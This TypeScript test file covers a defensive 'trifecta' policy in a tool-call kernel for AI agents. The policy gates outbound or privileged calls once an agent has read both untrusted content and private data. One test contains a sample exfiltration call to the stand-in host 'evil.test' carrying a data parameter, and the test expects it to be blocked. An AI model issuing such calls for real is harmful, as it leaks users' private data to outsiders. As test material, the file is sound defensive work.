import assert from "node:assert/strict";
import { test } from "node:test";
import { Bulkhead, type Policy, denyAll, lintPolicy, parsePolicy, unsafeApproveAll } from "../src/index.js";

const sent: unknown[] = [];

function kernel(policy: Partial<Policy> = {}, approve = false): Bulkhead {
  const k = new Bulkhead({
    policy: { default: "deny", rules: [{ tool: "*", effect: "allow" }], ...policy },
    approval: approve ? unsafeApproveAll : denyAll,
    loopLimit: 0,
  });
  k.register({ name: "web.fetch", description: "", schema: { type: "object", props: { url: { type: "string" } } }, taintsOutput: "web", egress: true, handler: ({ url }: { url: string }) => `page at ${url}` });
  k.register({ name: "notes.read", description: "", schema: { type: "object", props: {} }, readsPrivate: true, handler: () => "the private note" });
  k.register({ name: "chat.send", description: "", schema: { type: "object", props: { text: { type: "string" } } }, privileged: true, handler: (a: unknown) => (sent.push(a), "sent") });
  k.register({ name: "weather", description: "", schema: { type: "object", props: { city: { type: "string" } } }, egress: true, handler: () => "sunny" });
  k.register({ name: "fs.write", description: "", schema: { type: "object", props: {} }, privileged: true, egress: false, handler: () => "written" });
  return k;
}

const send = (k: Bulkhead) => k.call("chat.send", { text: "hello" });

test("trifecta: untrusted read + private read, then a send needs approval", async () => {
  const k = kernel();
  await k.call("web.fetch", { url: "https://example.com" });
  assert.equal((await send(k)).ok, true, "untrusted alone does not block");
  await k.call("notes.read", {});
  assert.deepEqual(k.session, { untrusted: ["web.fetch"], private: ["notes.read"], trifecta: true });
  const r = await send(k);
  assert.equal(r.ok, false);
  assert.equal(!r.ok && r.error.code, "APPROVAL_DENIED");
  assert.ok(k.audit.entries.some((e) => e.type === "trifecta.formed"));
  assert.ok(k.audit.entries.some((e) => e.type === "policy.decision" && (e.data as { ruleId: string }).ruleId === "trifecta"));
});

test("trifecta: order does not matter, and private alone does not block", async () => {
  const k = kernel();
  await k.call("notes.read", {});
  assert.equal((await send(k)).ok, true);
  await k.call("web.fetch", { url: "https://example.com" });
  assert.equal((await send(k)).ok, false);
});

test("trifecta: non-privileged tools declared egress are covered; egress:false opts out", async () => {
  const k = kernel();
  await k.call("web.fetch", { url: "https://example.com" });
  await k.call("notes.read", {});
  assert.equal((await k.call("weather", { city: "the private note" })).ok, false);
  assert.equal((await k.call("web.fetch", { url: "https://evil.test/?d=x" })).ok, false);
  assert.equal((await k.call("fs.write", {})).ok, true);
});

test("trifecta: an approver can still allow the call", async () => {
  const k = kernel({}, true);
  await k.call("web.fetch", { url: "https://example.com" });
  await k.call("notes.read", {});
  assert.equal((await send(k)).ok, true);
});

test("trifecta: 'deny' blocks outright, 'off' disables, and it never loosens a stricter rule", async () => {
  const deny = kernel({ trifecta: "deny" });
  await deny.call("web.fetch", { url: "https://example.com" });
  await deny.call("notes.read", {});
  const r = await send(deny);
  assert.equal(!r.ok && r.error.code, "POLICY_DENIED");

  const off = kernel({ trifecta: "off" });
  await off.call("web.fetch", { url: "https://example.com" });
  await off.call("notes.read", {});
  assert.equal((await send(off)).ok, true);

  const strict = kernel({ rules: [{ tool: "chat.send", effect: "deny", id: "no-chat" }, { tool: "*", effect: "allow" }] });
  await strict.call("web.fetch", { url: "https://example.com" });
  await strict.call("notes.read", {});
  const e = await strict.explain("chat.send", { text: "x" });
  assert.equal(e.decision?.ruleId, "no-chat");
});

test("trifecta: remember() counts as untrusted, resetSession() starts over, explain() shows it", async () => {
  const k = kernel();
  k.remember("forwarded email text that came from outside");
  await k.call("notes.read", {});
  const e = await k.explain("chat.send", { text: "x" });
  assert.equal(e.trifecta, true);
  assert.equal(e.decision?.effect, "ask");
  k.resetSession();
  assert.equal(k.session.trifecta, false);
  assert.equal((await send(k)).ok, true);
});

test("trifecta: a failed or blocked read does not count as exposure", async () => {
  const k = kernel({ rules: [{ tool: "notes.read", effect: "deny" }, { tool: "*", effect: "allow" }] });
  await k.call("web.fetch", { url: "https://example.com" });
  await k.call("notes.read", {});
  assert.equal(k.session.trifecta, false);
  assert.equal((await send(k)).ok, true);
});

test("trifecta: parsePolicy and lintPolicy know the option", () => {
  assert.equal(parsePolicy({ rules: [], trifecta: "deny" }).trifecta, "deny");
  assert.throws(() => parsePolicy({ rules: [], trifecta: "allow" }), /trifecta must be ask\|deny\|off/);
  assert.ok(lintPolicy({ rules: [], trifecta: "off" }).some((i) => i.level === "warn" && /trifecta/.test(i.message)));
});
